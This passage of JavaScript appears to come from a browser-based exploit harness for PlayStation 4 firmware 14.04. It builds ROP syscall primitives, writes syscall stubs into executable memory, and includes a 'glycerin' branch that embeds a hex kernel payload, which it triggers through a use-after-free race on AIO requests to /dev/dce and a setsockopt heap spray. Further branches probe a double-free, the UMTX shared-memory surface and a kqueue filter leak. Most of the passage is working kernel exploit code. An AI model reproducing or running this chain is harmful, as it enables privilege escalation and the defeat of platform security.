      if (((c.K.low + at) & 0xf) !== 0) at -= 8;
      const bytes = new Uint8Array(8 * insts.length);
      const bdv = new DataView(bytes.buffer);
      for (let i = 0; i < insts.length; ++i) put(bdv, 8 * i, insts[i]);
      keepAlive.push(bytes, bdv);
      return { bytes: bytes, at: at, sp: c.K.add32(at) };
    }
    function syscallRaw(num, a1, a2, a3, a4, a5, a6) {
      const donor = stubAddr.get(6) || stubAddr.get(20);
      if (!donor) throw new Error("syscallRaw: no donor stub");
      const words = [];
      const arg = function (g, v) { words.push(g); words.push(v); };
      if (a1 !== undefined) arg(G.POP_RDI_RET, a1);
      if (a2 !== undefined) arg(G.POP_RSI_RET, a2);
      if (a3 !== undefined) arg(G.POP_RDX_RET, a3);
      if (a4 !== undefined) arg(G.POP_RCX_RET, a4);
      if (a5 !== undefined) arg(G.POP_R8_RET, a5);
      if (a6 !== undefined) arg(G.POP_R9_RET, a6);
      arg(G.POP_RAX_RET, num);
      words.push(donor.add32(7));
      return runPrepared(prepareRaw(words));
    }
    const sc = (num, ...a) => callAddr(stubAddr.get(num), a);
    let synthPage = null;
    function syscallSynth(num, a1, a2, a3, a4, a5, a6) {
      if (!synthPage) {
        const m = sc(SYS.mmap, 0, 0x1000, 3, 0x1002, -1, 0);
        if (m.i32 === -1) throw new Error("synth mmap failed errno=" + errno());
        if (sc(SYS.mprotect, m, 0x1000, 7).i32 !== 0)
          throw new Error("synth mprotect failed errno=" + errno());
        synthPage = new int64(m.lo, m.hi);
      }
      const at = synthPage;
      const b = [0x48, 0xc7, 0xc0, num & 0xff, (num >>> 8) & 0xff,
        (num >>> 16) & 0xff, (num >>> 24) & 0xff, 0x49, 0x89, 0xca, 0x0f, 0x05, 0xc3];
      for (let i = 0; i < b.length; i++) p.write1(at.add32(i), b[i]);
      const args = [];
      if (a1 !== undefined) args.push(a1);
      if (a2 !== undefined) args.push(a2);
      if (a3 !== undefined) args.push(a3);
      if (a4 !== undefined) args.push(a4);
      if (a5 !== undefined) args.push(a5);
      if (a6 !== undefined) args.push(a6);
      return callAddr(at, args);
    }
    function errno() {
      const r = callAddr(errorFn, []);
      const a = new int64(r.lo, r.hi);
      return a.hi === 0 && a.low === 0 ? -1 : p.read4(a) | 0;
    }

    if (params.get("afterglow") === "hello") {
      /* A native hello: no afterglow import, no kernel. The values come from
         libkernel/libc calls made through the ROP host, and the bytes come
         from the same read primitive the probe uses. */
      const hex = function (addr, n) {
        let s = "";
        for (let i = 0; i < n; i++) {
          const b = p.read1(addr.add32(i)) & 0xff;
          s += (b < 16 ? "0" : "") + b.toString(16);
        }
        return s;
      };
      const val = function (r) { return (r && (r.i32 | 0)) || 0; };
      try {
        const pid = val(sc(SYS.getpid));
        const uid = val(sc(SYS.getuid));
        const ppid = val(sc(SYS.getppid));
        const tid = val(sc(SYS.thr_self));
        const e = callAddr(errorFn, []);
        const errnoPtr = new int64(e.lo, e.hi);
        const errglycerinl = p.read4(errnoPtr) | 0;
        const hello = "HELLO FROM PS4 14.04 VIA NATIVE WRITE\n";
        const bytes = new Uint8Array(hello.length);
        for (let i = 0; i < hello.length; i++) bytes[i] = hello.charCodeAt(i) & 0xff;
        keepAlive.push(bytes);
        const wrote = val(sc(SYS.write, 1, bufAddr(bytes.buffer), bytes.length));
        mark("HELLO", "native pid=" + pid + " uid=" + uid + " ppid=" + ppid + " tid=" + tid);
        mark("HELLO", "write(1) ret=" + (wrote | 0) + " errno=" + errglycerinl + " text=\"" + hello.trim() + "\"");
        mark("HELLO", "libkernel " + libkernelBase + " " + hex(libkernelBase, 16));
        mark("HELLO", "libwebkit " + webkitBase + " " + hex(webkitBase, 16));
        try {
          state("HELLO PS4 14.04  pid " + pid + "  uid " + uid + "  native write ret " + (wrote | 0), "ok");
        } catch (eState) {}
      } catch (eHello) {
        mark("HELLO-FAIL", eHello && eHello.message ? eHello.message : String(eHello));
      }
      finishUI(true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "glycerin") {
      /* glycerin 14.04 chain entry - no user payload yet.
         glycerin.bin is embedded as hex, mapped RWX, and reached through a
         landing pad whose address fills the 126-socket reclaim body.  The
         landing pad writes glycerin to the sink, calls glycerin.bin (ring 0), then
         writes RAN0 after it returns.  If RAN0 lands, the real chain ran
         and returned.  The AIO is freed by closing /dev/dce while it is
         still live, then the spray reclaims the freed 128-byte object. */
      const A = function (line) { mark("glycerin", line); };
      const rb = function (n) {
        var b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const putI32 = function (buf, off, val) {
        new DataView(buf).setInt32(off, val | 0, true);
      };
      const getU32 = function (buf, off) {
        return new DataView(buf).getUint32(off, true);
      };
      const getI32 = function (buf, off) {
        return new DataView(buf).getInt32(off, true);
      };
      const putPtr = function (buf, off, addr) {
        var dv = new DataView(buf);
        dv.setUint32(off, (addr.low === undefined ? addr : addr.low) >>> 0, true);
        dv.setUint32(off + 4, (addr.hi === undefined ? 0 : addr.hi) >>> 0, true);
      };
      const put64 = function (addr, lo, hi) {
        p.write8(addr, new int64(lo >>> 0, hi >>> 0));
      };
      const copyAt = function (addr, bytes) {
        for (var i = 0; i < bytes.length; i += 8) {
          var lo = 0, hi = 0;
          for (var k = 0; k < 4; k++) lo |= (bytes[i + k] || 0) << (8 * k);
          for (var k = 0; k < 4; k++) hi |= (bytes[i + 4 + k] || 0) << (8 * k);
          p.write8(addr.add32(i), new int64(lo >>> 0, hi >>> 0));
        }
      };
      const glycerin_HEX = "b9820000c00f3248c1e22089c04809c2488d8a40feffff0f20c04825fffffeff0f22c0b8eb040000beeb040000bf90e9ffff41b8eb000000668981637c1b00b8eb04000041b9eb00000041baeb000000668981bcce2f0041bbeb000000b890e9ffff66c781b40a0000ff264881c2f40800006689b1737c1b006689b9937c1b0066448981048b6200c681cd0a0000ebc6819dda2b00ebc681e1da2b00ebc6815ddb2b00ebc681a1db2b00ebc6814ddd2b00ebc681fde12b00ebc681cde22b00eb66448989ef936200c7819004000000000000c681c2040000eb66448991b904000066448999b5040000c68136233900eb66898124771b00c781d87c1b0090e93c01c78190e73b004831c0c3c681daae1f0037c681ddae1f0037c781802d100102000000488991882d1001c781ac2d1001010000000f20c0480d000001000f22c00f20c04825fffffeff0f22c0b8eb480000ba040000004531c04531c9be05000000668981a1571200b8eb060000bf05000000668981e357120041ba0100000048b84183bfa00400000041bb01000000488981eb571200b804000000668981fd571200b8498bffffc781f9571200498b87d0c681ff57120000c78106581200498bb7b06689910a581200c6810c58120000c7811e581200498b87406689b122581200c6812458120000c7812b581200498bb7206689b92f581200c6813158120000c78143581200498dbfc06644898147581200c6814958120000c7814f581200498dbfe06644898953581200c6815558120000c78162581200498dbf006644899166581200c6816858120000c7816e581200498dbf206644899972581200c68174581200006689817f581200c68181581200ff0f20c0480d000001000f22c031c0c3";

      try {
        A("start - chain");

        var dcePath = rb(10);
        var dceU8 = new Uint8Array(dcePath);
        var dceStr = "/dev/dce";
        for (var ci = 0; ci < dceStr.length; ci++)
          dceU8[ci] = dceStr.charCodeAt(ci) & 0xff;
        dceU8[dceStr.length] = 0;

        var dceFd = sc(SYS.open, bufAddr(dcePath), 2, 0).i32;
        A("dce fd=" + dceFd);
        if (dceFd < 0) {
          mark("glycerin-FAIL", "dce open errno=" + errno());
          state("glycerin: /dev/dce open failed", "fail");
          finishUI(false);
          return;
        }

        var SOCK_N = 126;
        var socks = [];
        for (var si = 0; si < SOCK_N; si++) {
          var fd = sc(SYS.socket, 2, 2, 0).i32;
          if (fd < 0) break;
          socks.push(fd);
        }
        A("sockets=" + socks.length);
        if (socks.length < 32) {
          mark("glycerin-FAIL", "socket pool too small errno=" + errno());
          state("glycerin: socket pool failed", "fail");
          finishUI(false);
          return;
        }

        var SINK_SIZE = 0x1000;
        var sink = rb(SINK_SIZE);
        new Uint8Array(sink).fill(0);
        var sinkAddr = bufAddr(sink);
        A("sink=" + sinkAddr.low.toString(16) + ":" +
          sinkAddr.hi.toString(16));

        /* decode the embedded glycerin.bin */
        var blob = new Uint8Array(glycerin_HEX.length >> 1);
        for (var hi2 = 0; hi2 < blob.length; hi2++)
          blob[hi2] = parseInt(glycerin_HEX.substr(hi2 * 2, 2), 16);
        A("glycerin hex len=" + glycerin_HEX.length + " bytes=" + blob.length);

        /* map glycerin plus the landing pad */
        var entryAddr = sinkAddr;
        var glycerinAddr = null;
        if (blob.length === 641) {
          var m = sc(SYS.mmap, 0, 0x2000, 7, 0x1002, -1, 0);
          if (m.i32 === -1) {
            A("mmap failed errno=" + errno());
          } else {
            var base = new int64(m.lo, m.hi);
            glycerinAddr = base.add32(0x100);
            copyAt(glycerinAddr, blob);

            /* landing pad:
                 mov rax, sink; mov dword [rax], "glycerin"
                 mov rax, glycerin; call rax
                 mov rax, sink; mov dword [rax+4], "RAN0"
                 ret */
            var pad = new Uint8Array(46);
            var pdv = new DataView(pad.buffer);
            pad[0] = 0x48; pad[1] = 0xB8;
            pdv.setUint32(2, sinkAddr.low >>> 0, true);
            pdv.setUint32(6, sinkAddr.hi >>> 0, true);
            pad[10] = 0xC7; pad[11] = 0x00;
            pdv.setUint32(12, 0x4156304E, true);
            pad[16] = 0x48; pad[17] = 0xB8;
            pdv.setUint32(18, glycerinAddr.low >>> 0, true);
            pdv.setUint32(22, glycerinAddr.hi >>> 0, true);
            pad[26] = 0xFF; pad[27] = 0xD0;
            pad[28] = 0x48; pad[29] = 0xB8;
            pdv.setUint32(30, sinkAddr.low >>> 0, true);
            pdv.setUint32(34, sinkAddr.hi >>> 0, true);
            pad[38] = 0xC7; pad[39] = 0x40; pad[40] = 0x04;
            pdv.setUint32(41, 0x304E4152, true);
            pad[45] = 0xC3;
            copyAt(base, pad);

            entryAddr = base;
            A("glycerin mapped=" + glycerinAddr.toString(16) +
              " entry=" + base.toString(16));
          }
        }
        if (entryAddr === sinkAddr) A("chain off - sink pointers only");

        /* The spray is not "a 104 byte option".  The option call takes a
           40 byte request that names two user buffers:

             +0   u32  1
             +8   ptr  sockaddr (16 bytes: len 16, AF_INET, port 1234, 10.0.0.1)
             +16  u32  16
             +24  ptr  body (104 bytes, lands in the 128 byte zone)
             +32  u32  104

           The kernel allocates a 104-byte object and copies the body into
           it.  Passing the body directly as the option value allocates an
           object with the wrong shape, which is what the last run did. */
        /* Free and refill must land in one CPU's allocator bucket, or the
           hole is never reused.  Pin this thread before the close. */
        var pinMask = rb(16);
        var pinId = new int64(0xffffffff, 0xffffffff);
        new Uint8Array(pinMask).fill(0);
        var pgRv = sc(SYS.cpuset_getaffinity, 3, 1, pinId, 16,
          bufAddr(pinMask)).i32;
        var savedMask = getU32(pinMask, 0);
        var pinCore = -1;
        for (var pc = 0; pc < 32; pc++)
          if (savedMask & (1 << pc)) { pinCore = pc; break; }
        new Uint8Array(pinMask).fill(0);
        if (pinCore >= 0) putI32(pinMask, 0, (1 << pinCore) >>> 0);
        var psRv = sc(SYS.cpuset_setaffinity, 3, 1, pinId, 16,
          bufAddr(pinMask)).i32;
        new Uint8Array(pinMask).fill(0);
        sc(SYS.cpuset_getaffinity, 3, 1, pinId, 16, bufAddr(pinMask));
        A("pin core=" + pinCore + " get=" + pgRv + " set=" + psRv +
          " back=0x" + getU32(pinMask, 0).toString(16));

        var BODY_SIZE = 104;
        var body = rb(BODY_SIZE);
        for (var qi = 0; qi < (BODY_SIZE >> 3); qi++)
          putPtr(body, qi * 8, entryAddr);
        var bodyAddr = bufAddr(body);

        var sa = rb(16);
        var saU8 = new Uint8Array(sa);
        saU8[0] = 16; saU8[1] = 2; saU8[2] = 0x04; saU8[3] = 0xD2;
        saU8[4] = 0x0a; saU8[5] = 0; saU8[6] = 0; saU8[7] = 1;
        var saAddr = bufAddr(sa);

        var sprayReq = rb(40);
        putI32(sprayReq, 0, 1);
        putI32(sprayReq, 4, 0);
        putPtr(sprayReq, 8, saAddr);
        putI32(sprayReq, 16, 16);
        putI32(sprayReq, 20, 0);
        putPtr(sprayReq, 24, bodyAddr);
        putI32(sprayReq, 32, BODY_SIZE);
        var sprayReqAddr = bufAddr(sprayReq);

        /* preflight: prove the option exists on this firmware before the
           race spends anything */
        var preRv = sc(SYS.setsockopt, socks[0], 17, 128,
          sprayReqAddr, 40).i32;
        A("spray preflight rv=" + preRv + " errno=" + errno());

        var aioReq = rb(40);
        putI32(aioReq, 32, dceFd);
        var submitStat = rb(4);
        var deleteStat = rb(4);
        var pollStat = rb(4);
        var norace = params.get("norace") === "1";
        A("setup done" + (norace ? " NORACE" : ", racing"));

        /* --- zone-128 drain: exhaust the per-CPU free list so the
           freed dce object is at the top after close --- */
        sc(SYS.close, dceFd);
        var DRAIN_N = 128;
        var drainSocks = [];
        for (var di = 0; di < DRAIN_N; di++) {
          var df = sc(SYS.socket, 2, 2, 0).i32;
          if (df < 0) break;
          drainSocks.push(df);
        }
        var drainFill = 0;
        for (var di = 0; di < drainSocks.length; di++) {
          if (sc(SYS.setsockopt, drainSocks[di], 17, 128,
            sprayReqAddr, 40).i32 === 0) drainFill++;
        }
        for (var di = 0; di < drainSocks.length; di++)
          sc(SYS.close, drainSocks[di]);
        A("drain=" + drainSocks.length + " fill=" + drainFill + " released");

        var glycerin_ATTEMPTS = 24;
        var won = false;
        if (!norace && preRv === 0) {
          for (var att = 0; att < glycerin_ATTEMPTS && !won; att++) {
            var dFd = sc(SYS.open, bufAddr(dcePath), 2, 0).i32;
            if (dFd < 0) { A("att" + att + " dce-fail"); continue; }

            putI32(aioReq, 32, dFd);
            new Uint8Array(submitStat).fill(0);
            var sRv = sc(SYS.aio_submit_cmd, 4097, bufAddr(aioReq), 1, 3,
              bufAddr(submitStat)).i32;
            if (sRv !== 0) {
              A("att" + att + " submit-fail=" + sRv);
              sc(SYS.close, dFd);
              continue;
            }
            var aioId = getU32(submitStat, 0);

            new Uint8Array(deleteStat).fill(0);
            sc(SYS.aio_multi_delete, bufAddr(submitStat), 1,
              bufAddr(deleteStat));
            var delSt = getI32(deleteStat, 0);

            sc(SYS.close, dFd);

            var spOk = 0;
            for (var sj = 0; sj < socks.length; sj++) {
              if (sc(SYS.setsockopt, socks[sj], 17, 128,
                sprayReqAddr, 40).i32 === 0) spOk++;
            }

            new Uint8Array(sink).fill(0);
            for (var round = 0; round < 3; round++) {
              var wp = Date.now() + 100;
              while (Date.now() < wp) {}
              for (var pi = 0; pi < 8; pi++) {
                new Uint8Array(pollStat).fill(0);
                sc(SYS.aio_multi_poll, bufAddr(submitStat), 1,
                  bufAddr(pollStat));
                var svC = new Uint8Array(sink);
                if (svC[0] === 0x4e || svC[0] === 0x45) break;
              }
              var svC = new Uint8Array(sink);
              if (svC[0] === 0x4e || svC[0] === 0x45) break;
            }

            var sv = new Uint8Array(sink);
            var entered = (sv[0] === 0x4e && sv[1] === 0x30 &&
                           sv[2] === 0x56 && sv[3] === 0x41);
            var ran = (sv[4] === 0x52 && sv[5] === 0x41 &&
                       sv[6] === 0x4e && sv[7] === 0x30);
            var pollV = getU32(pollStat, 0);

            if (entered || ran) {
              won = true;
              A("HIT att" + att + " id=" + aioId +
                " del=0x" + (delSt >>> 0).toString(16) +
                " spray=" + spOk + " poll=0x" + pollV.toString(16) +
                " " + (ran ? "RAN0" : "glycerin-ENTERED"));
            } else {
              A("att" + att + " id=" + aioId +
                " del=0x" + (delSt >>> 0).toString(16) +
                " spray=" + spOk + " poll=0x" + pollV.toString(16) +
                " no-entry");
            }

            new Uint8Array(deleteStat).fill(0);
            sc(SYS.aio_multi_delete, bufAddr(submitStat), 1,
              bufAddr(deleteStat));
          }
        }

        A("done won=" + won + " attempts=" + glycerin_ATTEMPTS);
        state("glycerin: " + (won ? "CHAIN HIT" : "no entry"),
          won ? "ok" : "fail");
        A("done - do not close browser; full power off");
      } catch (eN) {
        mark("glycerin-FAIL", eN && eN.message ? eN.message : String(eN));
        state("glycerin FAIL", "fail");
      }
      finishUI(true, true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "prolapse14") {
      /* Prolapse probe: is an AIO id still deletable after its request
         completed?  Real request shape is a 1-byte READ (cmd 1) on a
         socketpair: +0x08 nbyte, +0x10 buf, +0x20 fd.
         submit -> write one byte -> poll to done -> delete twice.
         delete2 status 0 means the id slot survived delete1 (double free).
         No spray in this probe. */
      const A = function (line) { mark("PROLAPSE", line); };
      const rb = function (n) {
        var b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const putI32 = function (buf, off, val) {
        new DataView(buf).setInt32(off, val | 0, true);
      };
      const getU32 = function (buf, off) {
        return new DataView(buf).getUint32(off, true);
      };
      const getI32 = function (buf, off) {
        return new DataView(buf).getInt32(off, true);
      };
      const putPtr = function (buf, off, addr) {
        var dv = new DataView(buf);
        dv.setUint32(off, (addr.low === undefined ? addr : addr.low) >>> 0, true);
        dv.setUint32(off + 4, (addr.hi === undefined ? 0 : addr.hi) >>> 0, true);
      };

      try {
        A("start");
        var sv = rb(8);
        var spRv = sc(SYS.socketpair, 1, 1, 0, bufAddr(sv)).i32;
        var fdR = getI32(sv, 0);
        var fdW = getI32(sv, 4);
        A("socketpair rv=" + spRv + " fds=" + fdR + "/" + fdW);
        if (spRv !== 0 || fdR < 0) {
          mark("PROLAPSE-FAIL", "socketpair errno=" + errno());
          state("prolapse: socketpair failed", "fail");
          finishUI(false);
          return;
        }

        var sink = rb(0x40);
        new Uint8Array(sink).fill(0);
        var one = rb(1);
        new Uint8Array(one)[0] = 0x41;

        var req = rb(40);
        putI32(req, 8, 1);                 /* nbyte = 1 */
        putPtr(req, 16, bufAddr(sink));    /* buf      */
        putI32(req, 32, fdR);              /* fd       */

        var idBuf = rb(4);
        var stBuf = rb(4);
        new Uint8Array(idBuf).fill(0);
        var sRv = sc(SYS.aio_submit_cmd, 1, bufAddr(req), 1, 3,
          bufAddr(idBuf)).i32;
        var id = getU32(idBuf, 0);
        A("submit cmd=1 rv=" + sRv + " id=" + id + " errno=" + errno());
        if (sRv !== 0 || id === 0) {
          new Uint8Array(idBuf).fill(0);
          var s2Rv = sc(SYS.aio_submit_cmd, 4097, bufAddr(req), 1, 3,
            bufAddr(idBuf)).i32;
          A("submit cmd=4097 rv=" + s2Rv + " id=" + getU32(idBuf, 0) +
            " errno=" + errno());
          state("prolapse: submit refused", "fail");
          finishUI(false);
          return;
        }

        var wRv = sc(SYS.write, fdW, bufAddr(one), 1).i32;
        A("write rv=" + wRv);

        var st = 0;
        for (var pi = 0; pi < 100; pi++) {
          new Uint8Array(stBuf).fill(0);
          sc(SYS.aio_multi_poll, bufAddr(idBuf), 1, bufAddr(stBuf));
          st = getU32(stBuf, 0);
          if ((st & 0xff) === 3) break;
          var spin = Date.now() + 5;
          while (Date.now() < spin) {}
        }
        var su = new Uint8Array(sink);
        A("poll st=0x" + st.toString(16) + " sink0=0x" + su[0].toString(16));

        new Uint8Array(stBuf).fill(0);
        var d1 = sc(SYS.aio_multi_delete, bufAddr(idBuf), 1,
          bufAddr(stBuf)).i32;
        var s1 = getI32(stBuf, 0);
        A("delete1 rv=" + d1 + " status=" + s1);

        new Uint8Array(stBuf).fill(0);
        var d2 = sc(SYS.aio_multi_delete, bufAddr(idBuf), 1,
          bufAddr(stBuf)).i32;
        var s2s = getI32(stBuf, 0);
        A("delete2 rv=" + d2 + " status=" + s2s);

        var acc = s1 === 0 && s2s === 0;
        A(acc ? "PROLAPSE-ACCEPTED - id reusable after delete"
             : "prolapse negative - second delete refused");
        state("prolapse: " + (acc ? "ACCEPTED" : "negative"),
          acc ? "ok" : "fail");

        sc(SYS.close, fdW);
        sc(SYS.close, fdR);
        A("done - full power off");
      } catch (eP) {
        mark("PROLAPSE-FAIL", eP && eP.message ? eP.message : String(eP));
        state("prolapse FAIL", "fail");
      }
      finishUI(true, true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "umtx14") {
      /* SA-24:14 surface probe: is UMTX_OP_SHM reachable on 14.04?
         _umtx_op(NULL, 25, UMTX_SHM_CREAT=1, key, NULL)  -> fd
         _umtx_op(NULL, 25, UMTX_SHM_DESTROY=4, key, NULL) -> 0
         Sequential only: no race, no thread, no spray.

         14.04 note: the raw donor-tail path (syscallRaw) is retired here.
         The 14.04 close stub is ... 0f 05 72 01 c3 (a carry branch the old
         classic-tail check does not expect), and both prior boots died
         inside syscallRaw before op25 could be reached or attributed. This
         probe uses a real 454 stub when the page exports one; otherwise it
         synthesizes one in an executable mapping and gives it an explicit
         -1/errno return, so an op25 EINVAL is reported instead of crashing
         the renderer.

         Op 11 (UMTX_OP_WAIT_UINT) is the control: key[0] is 0x55, val is
         0xdeadbeef, so FreeBSD's do_wait returns 0 without sleeping. */
      const A = function (line) { mark("UMTX14", line); };
      const rb = function (n) {
        var b = new ArrayBuffer(n);
        keepAlive.push(b);
        return b;
      };
      const hx = function (v) {
        return (v.low >>> 0).toString(16) + ":" + (v.hi >>> 0).toString(16);
      };
      try {
        A("start");
        const keyBuf = rb(0x1000);
        new Uint8Array(keyBuf).fill(0x55);
        const key = bufAddr(keyBuf);
        const errnoSlot = key.add32(0x800);
        const zeroErr = function () {
          try { p.write8(errnoSlot, new int64(0, 0)); } catch (e) {}
        };
        const readErr = function () {
          try { return p.read4(errnoSlot) | 0; } catch (e) { return -1; }
        };
        A("key=0x" + hx(key));
        A("stubs 454=" + (stubAddr.has(454) ? "yes" : "no") +
          " 533=" + (stubAddr.has(533) ? "yes" : "no") +
          " 477=" + (stubAddr.has(477) ? "yes" : "no"));

        let callUm = null;
        let synth = false;
        if (stubAddr.has(454)) {
          callUm = function (a, b, c, d, e) {
            return sc(454, a, b, c, d, e);
          };
          A("path real stub 454");
        } else {
          const donor = stubAddr.get(6) || stubAddr.get(20);
          if (!donor || !stubAddr.has(SYS.mmap)) {
            A("no 454 stub and no donor/mmap - stop");
          } else {
            const w0 = p.read4(donor) >>> 0;
            const w1 = p.read4(donor.add32(4)) >>> 0;
            const w2 = p.read4(donor.add32(8)) >>> 0;
            if ((w0 & 0x00ffffff) !== 0x00c0c748 ||
                (w1 >>> 24) !== 0x49 ||
                (w2 & 0x00ffffff) !== 0x00ca8949 ||
                (w2 >>> 24) !== 0x0f) {
              A("donor prefix not usable - stop");
            } else {
              let jaddr = null;
              let how = "";
              const bad = function (m) {
                return !m || (m.lo === 0 && m.hi === 0) ||
                  (m.lo === 0xffffffff && m.hi === 0xffffffff);
              };
              if (stubAddr.has(533)) {
                const jfd = sc(533, 0, 0x4000, 7).i32;
                A("jitshm fd=" + jfd +
                  (jfd < 0 ? " errno=" + errno() : ""));
                if (jfd >= 0) {
                  const jm = sc(SYS.mmap, 0, 0x4000, 7, 1, jfd, 0);
                  if (!bad(jm)) {
                    jaddr = new int64(jm.lo >>> 0, jm.hi >>> 0);
                    how = "jitshm";
                  } else {
                    A("jitshm mmap failed errno=" + errno());
                  }
                  if (jfd > 2) { try { sc(SYS.close, jfd); } catch (e) {} }
                }
              } else {
                A("no jitshm stub 533");
              }
              if (!jaddr) {
                const am = sc(SYS.mmap, 0, 0x4000, 7, 0x1002, -1, 0);
                if (!bad(am)) {
                  jaddr = new int64(am.lo >>> 0, am.hi >>> 0);
                  how = "anon";
                } else {
                  A("anon mmap failed errno=" + errno());
                }
              }
              if (jaddr) {
                const sb = new Uint8Array(48);
                const sdv = new DataView(sb.buffer);
                sdv.setUint32(0, ((w0 & 0x00ffffff) | (0xc6 << 24)) >>> 0, true);
                sdv.setUint32(4, ((w1 & 0xff000000) | (454 >>> 8)) >>> 0, true);
                sdv.setUint32(8, w2, true);
                sdv.setUint32(12, 0x48c30172, true);
                const elo = errnoSlot.low >>> 0, ehi = errnoSlot.hi >>> 0;
                const hb = [
                  0x48, 0xb9,
                  elo & 0xff, (elo >>> 8) & 0xff,
                  (elo >>> 16) & 0xff, (elo >>> 24) & 0xff,
                  ehi & 0xff, (ehi >>> 8) & 0xff,
                  (ehi >>> 16) & 0xff, (ehi >>> 24) & 0xff,
                  0x89, 0x01,
                  0x48, 0xc7, 0xc0, 0xff, 0xff, 0xff, 0xff,
                  0xc3,
                ];
                for (let i = 0; i < hb.length; i++) sb[15 + i] = hb[i];
                for (let off = 0; off < 48; off += 8) {
                  p.write8(jaddr.add32(off), new int64(
                    sdv.getUint32(off, true),
                    sdv.getUint32(off + 4, true)));
                }
                const chk0 = p.read4(jaddr) >>> 0;
                const chk1 = p.read4(jaddr.add32(4)) >>> 0;
                if (chk0 !== sdv.getUint32(0, true) ||
                    chk1 !== sdv.getUint32(4, true)) {
                  A("synth verify failed - stop");
                } else {
                  callUm = function (a, b, c, d, e) {
                    return callAddr(jaddr, [a, b, c, d, e]);
                  };
                  synth = true;
                  A("path synth " + how + " @" + hx(jaddr));
                }
              } else {
                A("no executable mapping - stop");
              }
            }
          }
        }

        if (!callUm) {
          A("no call path - stop");
        } else {
          zeroErr();
          const ctl = callUm(key, 11, 0xdeadbeef, 0, 0).i32;
          const ctlErr = ctl < 0 ? (synth ? readErr() : errno()) : 0;
          A("ctl wait_uint rv=" + ctl + " errno=" + ctlErr);
          if (ctl !== 0) {
            A("op 11 did not return 0 - stop");
          } else {
            zeroErr();
            A("creat call op=25 val=1");
            const cr = callUm(0, 25, 1, key, 0).i32;
            const crErr = cr < 0 ? (synth ? readErr() : errno()) : 0;
            A("creat rv=" + cr + " errno=" + crErr);
            if (cr < 0) {
              A("UMTX_SHM op25 absent/refused - stop");
              state("umtx14: SHM absent", "fail");
            } else {
              const fd = cr;
              zeroErr();
              const dr = callUm(0, 25, 4, key, 0).i32;
              const drErr = dr < 0 ? (synth ? readErr() : errno()) : 0;
              A("destroy rv=" + dr + " errno=" + drErr + " fd=" + fd);
              if (fd > 2) { try { sc(SYS.close, fd); } catch (e) {} }
              const ok = dr === 0;
              A(ok ? "UMTX_SHM PRESENT - create+destroy ok"
                   : "UMTX_SHM creat ok, destroy failed");
              state(ok ? "umtx14: SHM works" : "umtx14: destroy failed",
                ok ? "ok" : "fail");
            }
          }
        }
        A("done - full power off");
      } catch (eU) {
        mark("UMTX14-FAIL", eU && eU.message ? eU.message : String(eU));
        state("umtx14 FAIL", "fail");
      }
      finishUI(true, true);
      try { history.replaceState(null, "", "../recon/"); } catch (e) {}
      return;
    }

    if (params.get("afterglow") === "kv14") {
      /* Hx1400 stage-2 probe for 14.04.
         The 14.00 route leak was a sysctl table; on 14.04 that table has
         no kernel pointers. The exploit's own leak scan does not need a
         kernel base until stage 4.

         Default run: open /dev/dce, make a kqueue, register one kevent
         with filter -18 and flags=EV_ADD. This only asks whether the dce
         fo_kqfilter accepts the private filter; no socket spray and no
         victim objects.

         scanids=1: the private filter id is a registration-order number,
         not an ABI constant. Sweep -12..-47 on the dce fd and list the ids
         the kernel accepts; a hit is a candidate, and the next run repeats
         the one-plant with filter=<id>. No spray either.

         full=1: arm 256 AF_INET6 sockets with 248-byte IPV6_RTHDR blobs,
         open /dev/dce once, plant filter -18, and sweep the victims for
         [8]==page and [12]==0. If the plant returns 0 and exactly one
         victim is held, the dce kqfilter primitive exists on 14.04 and
         stage 3 is the next run. EINVAL/ENOENT closes the lane and leaves
         the glycerin AIO branch as the only in-tree path.

         Read-only with respect to kernel text: no kernel write, no patch. */
      const A = function (line) { mark("KV14", line); };
      try {
        A("start - dce/kevent stage2 probe");
        const hxmod = await import("./hx_kevent.js?v=kv14j");
        const hxlog = function (tag, detail) {
          const text = tag +
            (detail === undefined || detail === ""
              ? "" : "  " + String(detail));
          const posted = /^(KV-ATTEMPT|KV-REPACKED|KV-PLANT|KV-SWEEP|KV-HELD|KV-HELD-FAIL|KV-KVA|KV-ODD|KV-HIT-OFF|SPRAY|ARMS|NATIVES|FIN|KV14|KV14-FAIL)/.test(tag);
          mark(posted ? "KV14" : "KV14-LOCAL", text);
        };
        const hxctx = {
          sc: function () { return sc.apply(null, arguments); },
          p: p,
          bufAddr: bufAddr,
          keepAlive: keepAlive,
          stubAddr: stubAddr,
          libkernelBase: libkernelBase,
          callAddr: callAddr,
          errno: errno,
          params: params,
          mark: hxlog,
          markSync: hxlog,
        };
        const full = params.get("full") === "1";
        const scanIds = params.get("scanids") === "1";
        const sweep = params.get("sweep") === "1";
        if (full && !params.get("tries")) params.set("tries", "32");
        const res = scanIds
          ? await hxmod.runFilterIdScan(hxctx)
          : sweep
            ? await hxmod.runFilterSweep(hxctx)
            : full
              ? await hxmod.runLeakProbe(hxctx)
              : await hxmod.runFilterProbe(hxctx);
        if (sweep) {
          if (res.target >= 0) {
            A("sweep held filter=" + res.filterId +
              " dce=" + res.dce + " target=" + res.target +
              " page=0x" + res.page.toString(16));
            A("PRESENT - stage 2 filter found; stage 3 is a combined run");
          } else {
            A("sweep none - no candidate filter held");
          }
        } else if (scanIds) {
          A("fid dce=" + res.dce + " hits=" +
            (res.hits.length ? res.hits.join(",") : "none"));
          A(res.hits.length
            ? "HIT - next run is full=1&filter=<id>"
            : "ABSENT - no dynamic dce kqfilter");
        } else if (full) {
          A("held dce=" + res.dce + " target=" + res.target +
            " page=0x" + res.page.toString(16) +
            " cand=" + res.cand);
          A("PRESENT - stage 3 is next; do not close the browser");
        } else {
          A("filter dce=" + res.dce + " kq=" + res.kq +
            " rc=" + res.rc);
          A(res.rc === 0
            ? "PRESENT - next run is the full one-plant scan"
            : "ABSENT - Hx1400 dce/kevent lane closed");
        }
        A("done - full power off");
      } catch (eKv) {
        mark("KV14-FAIL", eKv && eKv.message ? eKv.message : String(eKv));
        state("kv14 probe failed - see log", "fail");
        A("done - full power off");
      }
      try {
        await fetch("/api/finder/blob?name=ps4-1404-kv14", {
          method: "POST", body: lines.join("\n") + "\n", cache: "no-store",
        });
